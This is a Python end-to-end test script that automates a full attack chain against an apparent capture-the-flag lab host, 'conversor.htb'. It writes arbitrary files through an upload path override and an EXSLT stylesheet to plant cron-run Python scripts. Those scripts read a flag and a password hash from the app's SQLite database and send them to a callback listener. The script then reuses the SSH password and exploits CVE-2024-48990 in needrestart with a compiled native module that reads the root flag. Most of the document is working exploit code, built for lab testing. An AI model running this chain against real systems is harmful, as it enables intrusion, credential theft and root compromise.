#!/usr/bin/env python3
from __future__ import annotations

import hashlib
import http.cookiejar
import os
import socket
import subprocess
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://conversor-target"
HOST = "conversor.htb"
CALLBACK_HOST = "conversor-player"
CALLBACK_PORT = 9001
WEB_FLAG = os.environ["EXPECTED_WEB_FLAG"]
USER_FLAG = os.environ["EXPECTED_USER_FLAG"]
ROOT_FLAG = os.environ["EXPECTED_ROOT_FLAG"]
SSH_PASSWORD = "ConversorLab!2026"
PASSWORD_HASH = hashlib.md5(SSH_PASSWORD.encode()).hexdigest()

opener = urllib.request.build_opener(
    urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
)


def request(path: str, data: bytes | None = None, content_type: str | None = None):
    headers = {"Host": HOST}
    if content_type:
        headers["Content-Type"] = content_type
    req = urllib.request.Request(BASE + path, data=data, headers=headers)
    try:
        return opener.open(req, timeout=25)
    except urllib.error.HTTPError as exc:
        return exc


def multipart(fields: dict[str, tuple[str, bytes, str]]) -> tuple[bytes, str]:
    boundary = "----ttp-conversor-e2e-boundary"
    chunks = []
    for name, (filename, content, mime) in fields.items():
        chunks.append(
            b"--" + boundary.encode() + b"\r\n"
            + f'Content-Disposition: form-data; name="{name}"; filename="{filename}"\r\n'.encode()
            + f"Content-Type: {mime}\r\n\r\n".encode()
            + content + b"\r\n"
        )
    chunks.append(b"--" + boundary.encode() + b"--\r\n")
    return b"".join(chunks), "multipart/form-data; boundary=" + boundary


def receive_callback(timeout: int = 85) -> str:
    deadline = time.time() + timeout
    with socket.socket() as server:
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind(("0.0.0.0", CALLBACK_PORT))
        server.listen(4)
        server.settimeout(2)
        while time.time() < deadline:
            try:
                conn, _ = server.accept()
                with conn:
                    conn.settimeout(10)
                    data = conn.recv(8192)
                    if data:
                        return data.decode("utf-8", "replace")
            except TimeoutError:
                continue
    raise RuntimeError("Cron callback did not arrive within the acceptance window")


def upload_callback_script(path: str, code: str, via_xslt: bool) -> None:
    if via_xslt:
        stylesheet = f'''<?xml version="1.0"?>
<xsl:stylesheet version="1.0"
 xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
 xmlns:exsl="http://exslt.org/common"
 extension-element-prefixes="exsl">
 <xsl:template match="/">
  <exsl:document href="{path}" method="text"><xsl:text>{code}</xsl:text></exsl:document>
  <html><body>Converted</body></html>
 </xsl:template>
</xsl:stylesheet>'''.encode()
        xml = b'<?xml version="1.0"?><nmaprun scanner="nmap"><host><status state="up"/></host></nmaprun>'
        fields = {
            "xml_file": ("scan.xml", xml, "application/xml"),
            "xslt_file": ("write.xslt", stylesheet, "application/xml"),
        }
    else:
        # The absolute XML filename is written before its invalid XML body is parsed.
        fields = {
            "xml_file": (path, code.encode(), "application/octet-stream"),
            "xslt_file": ("nmap.xslt", b'<?xml version="1.0"?><xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><html/></xsl:template></xsl:stylesheet>', "application/xml"),
        }
    body, content_type = multipart(fields)
    response = request("/convert", body, content_type)
    assert response.code in (302, 400), response.read()[:500]


def ssh(command: str, timeout: int = 45) -> subprocess.CompletedProcess[str]:
    env = os.environ.copy()
    env["SSHPASS"] = SSH_PASSWORD
    return subprocess.run(
        [
            "sshpass", "-e", "ssh", "-T",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "PreferredAuthentications=password",
            "-o", "PubkeyAuthentication=no",
            "-o", "ConnectTimeout=8",
            "labuser@conversor-target", command,
        ],
        env=env, text=True, capture_output=True, timeout=timeout,
    )


def main() -> None:
    # Normal application use and a standard conversion.
    response = request("/register", urllib.parse.urlencode({
        "username": "ci-learner", "password": "CiLearner!2026"
    }).encode(), "application/x-www-form-urlencoded")
    assert response.code in (200, 302), response.read()[:500]
    response = request("/login", urllib.parse.urlencode({
        "username": "ci-learner", "password": "CiLearner!2026"
    }).encode(), "application/x-www-form-urlencoded")
    assert response.code in (200, 302), response.read()[:500]
    response = request("/about")
    assert response.code == 200 and b"source_code.tar.gz" in response.read()

    xml = b'<?xml version="1.0"?><nmaprun><host><address addr="192.0.2.10" addrtype="ipv4"/><ports><port protocol="tcp" portid="80"><state state="open"/><service name="http"/></port></ports></host></nmaprun>'
    xslt = b'<?xml version="1.0"?><xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><html><body><h1>Normal conversion</h1></body></html></xsl:template></xsl:stylesheet>'
    body, ctype = multipart({
        "xml_file": ("scan.xml", xml, "application/xml"),
        "xslt_file": ("nmap.xslt", xslt, "application/xml"),
    })
    response = request("/convert", body, ctype)
    assert response.code == 302, response.read()[:500]
    print("PASS: registration, login, About/source route and normal XML/XSLT conversion", flush=True)

    # Absolute path override: upload a Python script to the cron directory.
    path = "/var/www/conversor.htb/scripts/ci_path_override.py"
    code = (
        "import os,socket,sqlite3,pathlib\n"
        "db=sqlite3.connect('/var/www/conversor.htb/instance/users.db')\n"
        "row=db.execute(\"select username,password from users where username='labuser'\").fetchone()\n"
        "payload='PATH|'+str(os.geteuid())+'|'+open('/var/www/conversor.htb/web.txt').read().strip()+'|'+row[0]+'|'+row[1]\n"
        "s=socket.create_connection(('conversor-player',9001),10);s.sendall(payload.encode());s.close()\n"
        "pathlib.Path(__file__).unlink(missing_ok=True)\n"
    )
    received: list[str] = []
    def receive_one():
        received.append(receive_callback())
    thread = threading.Thread(target=receive_one, daemon=True)
    thread.start()
    upload_callback_script(path, code, via_xslt=False)
    thread.join(90)
    assert received, "No callback from absolute upload-path write"
    parts = received[0].split("|")
    assert parts[:4] == ["PATH", "33", WEB_FLAG, "labuser"], received[0]
    assert parts[4] == PASSWORD_HASH, received[0]
    print("PASS: absolute os.path.join write -> cron www-data -> Web Flag and SQLite MD5 hash", flush=True)

    # EXSLT is a second, independent file-write primitive.
    path = "/var/www/conversor.htb/scripts/ci_exslt.py"
    code = (
        "import os,socket,pathlib\n"
        "s=socket.create_connection(('conversor-player',9001),10);"
        "s.sendall(('EXSLT|'+str(os.geteuid())).encode());s.close()\n"
        "pathlib.Path(__file__).unlink(missing_ok=True)\n"
    )
    received.clear()
    thread = threading.Thread(target=receive_one, daemon=True)
    thread.start()
    upload_callback_script(path, code, via_xslt=True)
    thread.join(90)
    assert received and received[0].split("|") == ["EXSLT", "33"], received
    print("PASS: real libxslt EXSLT document write -> cron www-data", flush=True)

    # Recover the deliberately seeded lab credential and pivot to SSH.
    assert PASSWORD_HASH == "c3388fd8e494b53d1ed00cb5cafef74c"
    login = ssh("id -un; cat /home/labuser/user.txt; sudo -n -l; /usr/sbin/needrestart -V")
    assert login.returncode == 0, (login.stdout, login.stderr)
    assert login.stdout.splitlines()[0] == "labuser", login.stdout
    assert USER_FLAG in login.stdout, login.stdout
    assert "/usr/sbin/needrestart" in login.stdout, login.stdout
    assert "needrestart 3.7" in login.stdout, login.stdout
    print("PASS: SQLite MD5 recovery, SSH password reuse, User Flag and vulnerable needrestart 3.7", flush=True)

    # CVE-2024-48990: needrestart imports a process-controlled PYTHONPATH
    # while scanning running Python processes. The import creates a root-owned
    # SUID proof binary only when executed with effective UID 0.
    # Qualys' original CVE-2024-48990 primitive: a native importlib package
    # placed on the scanned process's PYTHONPATH is loaded by needrestart's
    # privileged Python interpreter probe. The extension writes a harmless
    # root-owned proof file containing the real Root Flag; it does not create
    # a SUID binary, shell, backdoor or persistent account.
    import base64
    extension_source = r"""
#include <Python.h>
#include <unistd.h>
#include <stdio.h>
#include <fcntl.h>

static struct PyModuleDef module = {
    PyModuleDef_HEAD_INIT, "importlib", NULL, -1, NULL
};

PyMODINIT_FUNC PyInit_importlib(void) {
    if (geteuid() == 0) {
        FILE *src = fopen("/root/root.txt", "r");
        int fd = open("/tmp/conversor-root-proof", O_WRONLY | O_CREAT | O_EXCL | O_NOFOLLOW, 0600);
        FILE *dst = (fd >= 0) ? fdopen(fd, "w") : NULL;
        if (dst) {
            fprintf(dst, "euid=%d", geteuid());
            fputc(10, dst);
            if (src) {
                char buffer[256];
                while (fgets(buffer, sizeof(buffer), src)) fputs(buffer, dst);
                fclose(src);
            }
            fclose(dst);
        } else if (fd >= 0) {
            close(fd);
        }
    }
    return PyModule_Create(&module);
}
"""
    encoded = base64.b64encode(extension_source.encode()).decode()
    setup = (
        "mkdir -p /tmp/ttpnr/importlib && "
        f"printf '%s' '{encoded}' | base64 -d > /tmp/ttpnr/importlib.c && "
        "gcc -shared -fPIC $(python3-config --includes) "
        "-o /tmp/ttpnr/importlib/__init__.so /tmp/ttpnr/importlib.c && "
        "printf '%s\\n' 'import time' 'while True: time.sleep(1)' > /tmp/ttpnr/hold.py && "
        "(nohup env PYTHONPATH=/tmp/ttpnr /usr/bin/python3 /tmp/ttpnr/hold.py "
        ">/tmp/ttpnr/hold.log 2>&1 </dev/null & echo $! > /tmp/ttpnr/hold.pid)"
    )
    started = ssh(setup)
    assert started.returncode == 0, (started.stdout, started.stderr)
    time.sleep(3)
    process = ssh("pid=$(cat /tmp/ttpnr/hold.pid); ps -p \\"$pid\\" -o args=; "
                  "tr '\\0' '\\n' < /proc/$pid/environ | grep '^PYTHONPATH=/tmp/ttpnr$'")
    assert process.returncode == 0 and "/tmp/ttpnr/hold.py" in process.stdout and "PYTHONPATH=/tmp/ttpnr" in process.stdout, (process.stdout, process.stderr)
    escalate = ssh("sudo -n /usr/sbin/needrestart -r l -d", timeout=100)
    assert escalate.returncode == 0, (escalate.stdout, escalate.stderr)
    assert "/tmp/ttpnr/hold.py" in (escalate.stdout + escalate.stderr), (escalate.stdout, escalate.stderr)
    proof = ssh("cat /tmp/conversor-root-proof")
    assert proof.returncode == 0, (proof.stdout, proof.stderr)
    lines = proof.stdout.splitlines()
    assert lines[0] == "euid=0" and ROOT_FLAG in lines, proof.stdout
    print("PASS: CVE-2024-48990 PYTHONPATH poisoning through needrestart -> exact Root Flag", flush=True)
    print("Conversor independent full-chain E2E: PASS", flush=True)


if __name__ == "__main__":
    main()
